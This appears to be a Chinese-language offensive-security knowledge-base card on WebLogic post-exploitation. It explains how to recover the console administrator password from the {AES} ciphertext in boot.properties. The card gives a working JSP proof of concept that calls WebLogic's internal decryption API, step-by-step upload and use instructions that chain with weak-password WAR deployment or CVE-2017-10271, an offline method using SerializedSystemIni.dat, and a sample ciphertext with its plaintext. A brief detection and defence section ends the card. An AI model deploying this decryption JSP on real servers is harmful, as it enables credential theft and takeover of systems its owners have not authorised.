---
id: web-java-component-weblogic-boot-properties-aes-incontainer-jsp-decrypt
title: WebLogic 管理员口令 {AES} 密文在线解密：上传 JSP 调 SerializedSystemIni.getEncryptionService() + ClearOrEncryptedService.decrypt 还原 boot.properties 明文（离线需 SerializedSystemIni.dat + boot.properties）
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-boot-properties-aes-incontainer-jsp-decrypt
tags:
- java
- weblogic
- credential
- decrypt
- boot-properties
- jsp
- post-exploitation
- aes
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:11:32+08:00'
  notes: 已对照原文及 img09/10 核对：JSP 调用 SerializedSystemIni.getEncryptionService 与 ClearOrEncryptedService.decrypt、boot.properties 密文与 1qaz@WSX 回显、离线 SerializedSystemIni.dat 方式均与原文一致；dedup likely_duplicate 为 jdbc 数据源离线解密卡，目标（console 管理员口令 vs JDBC 口令）与过程（容器内 JSP 在线 vs 离线取文件+工具）不同，--force 理由成立；原文未给受影响版本，未设 affected_versions。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-boot-properties-aes-incontainer-jsp-decrypt/
draft: false
kb_aliases:
- WebLogic boot.properties 解密
- ClearOrEncryptedService 解密
- '{AES} 密文 在线解密'
- SerializedSystemIni 解密 JSP
- WebLogic 管理员口令 解密
- weblogic 密文 离线解密
---

## 一句话结论

拿到 WebLogic 容器内 JSP 执行（部署 WAR、反序列化写 JSP、webshell 等）后，可放一个 JSP 调用 `weblogic.security.internal.SerializedSystemIni.getEncryptionService()` 取得本域加密服务，再用 `weblogic.security.internal.encryption.ClearOrEncryptedService(es).decrypt(s)` 解密 `{AES}…` 密文；原文把 `boot.properties`（默认相对路径 `../../../Server/security/boot.properties`）里 console 管理员的 `password={AES}…` 填进 `s`，访问 JSP 即输出 `Decrypted Password is:1qaz@WSX`（img09）。没有容器执行能力时则走离线：取 `SerializedSystemIni.dat` 与 `boot.properties` 两个文件用解密工具还原（img10）。

## 原理

- **密文来源**：WebLogic 把管理员用户名/口令以 `{AES}<base64>` 形式存放在域下 `servers/<server>/security/boot.properties`，如 `username={AES}…`、`password={AES}wfFNcH6k+9Nz22r1gCMnylgUr9Ho5kz8nDgib/TuOZU=`；启动时由 WebLogic 自己解密使用。
- **在线解密**：`weblogic.security.internal.SerializedSystemIni` 负责加载域安全配置（域 `security/SerializedSystemIni.dat`）并返回 `EncryptionService`；`weblogic.security.internal.encryption.ClearOrEncryptedService(es).decrypt(cipher)` 对 `{AES}` 密文返回明文。这些类在 WebLogic 容器类路径中，JSP 直接 import 即可；容器运行在正确域上，无需把 dat 文件带出来。
- **离线解密**：把 `SerializedSystemIni.dat` 与 `boot.properties` 一起取出，用能解析该 dat 的解密工具对密文解密（原文 img10：工具选择 `SerializedSystemIni.dat`，输入 `{AES}…` 得 `1qaz@WSX`）。
- **为什么成立**：加密的目的只是避免明文落盘；只要能在同一域进程内调用它的解密 API（或读出 dat），密文即可还原为明文。

## 触发条件

- 有 WebLogic 容器内 JSP 运行/部署能力（弱口令控制台部署 WAR、CVE-2017-10271 等反序列化写 JSP、已有 webshell）。
- 域模式部署，`boot.properties` 中存在 `{AES}`（或老版本 `{3DES}`）密文（原文环境 WebLogic 10.3.6.0，img01）。
- 在线方式：JSP 能加载 WebLogic 内部安全类；离线方式：可读出 `SerializedSystemIni.dat` 与 `boot.properties`。
- 密文与 dat 属于同一域。

## 利用步骤

1. 找到 `boot.properties`：`user_projects/domains/<domain>/servers/<server>/security/boot.properties`，取 `username={AES}…`、`password={AES}…`。
2. 把下面的 JSP 上传/写入 Web 可访问目录（如 bea_wls_internal 的 war 目录）。
3. 将 `s` 改为 `password=` 后的 `{AES}…` 密文。
4. 访问该 JSP，页面返回 `Decrypted Password is:<明文>`（原文 `1qaz@WSX`）。
5. 用明文登录 console；或转离线方式：取 `security/SerializedSystemIni.dat` + `boot.properties` 用工具解（原文 img10）。

## PoC

```jsp
<%@page pageEncoding="utf-8"%>
<%@page import="weblogic.security.internal.*,weblogic.security.internal.encryption.*"%>
<%
   EncryptionService es = null;
   ClearOrEncryptedService ces = null;
    String s = null;
    s="{AES}wfFNcH6k+9Nz22r1gCMnylgUr9Ho5kz8nDgib/TuOZU=";
    es = SerializedSystemIni.getEncryptionService();
    if (es == null) {
       out.println("Unable to initialize encryption service");
        return;
    }
    ces = new ClearOrEncryptedService(es);
    if (s != null) {
        out.println("\nDecrypted Password is:" + ces.decrypt(s));
    }
%>
```

（原文 img09 返回 `Decrypted Password is:1qaz@WSX`；`s` 填 boot.properties 的 `password=` 值。）

```text
# 离线（原文 img10）：选 SerializedSystemIni.dat，输入密文
密文: {AES}wfFNcH6k+9Nz22r1gCMnylgUr9Ho5kz8nDgib/TuOZU=
结果: 1qaz@WSX
```

## 变体与关联

- 关联 `[[web-java-component-weblogic-jdbc-cipher-serializedsystemini-decrypt]]`：同族离线解密（JDBC 数据源 `{AES}` 口令 + SerializedSystemIni.dat）；本卡为容器内 JSP 在线解密 boot.properties 管理员口令。
- 关联 `[[web-java-component-weblogic-console-weak-password-war-deploy-shell]]`：弱口令部署 WAR 拿到 JSP 后可用本卡还原 boot.properties 口令。
- 关联 `[[web-java-component-weblogic-cve-2017-10271-xmldecoder-printwriter-jsp-webshell]]`：反序列化写 JSP 取得容器内执行，从而放置解密 JSP。
- 变体：`{3DES}` 等老版本算法前缀同样可由 `ClearOrEncryptedService` 解密；dat 可从同域其它节点/备份取；没有 JSP 权限时纯离线解密。
- 边界：改密后 boot.properties 密文会更新（旧密文失效）；JSP 类加载隔离/非 WebLogic 服务器 JVM 无法 import 这些类时在线方式失败。

## 检测与防御

- 检测：Web 目录/ bea_wls_internal 下出现引用 `SerializedSystemIni`、`ClearOrEncryptedService`、`Decrypted Password` 的 JSP；访问 `SerializedSystemIni.dat` 的文件读行为。
- 防御：boot.properties 权限收紧到服务账号；域目录与 security 目录最小权限；避免控制台弱口令与暴露 wls-wsat；WAF/文件监控拦截写入 JSP；对域安全文件访问审计，改密后确认旧 boot.properties 已失效。
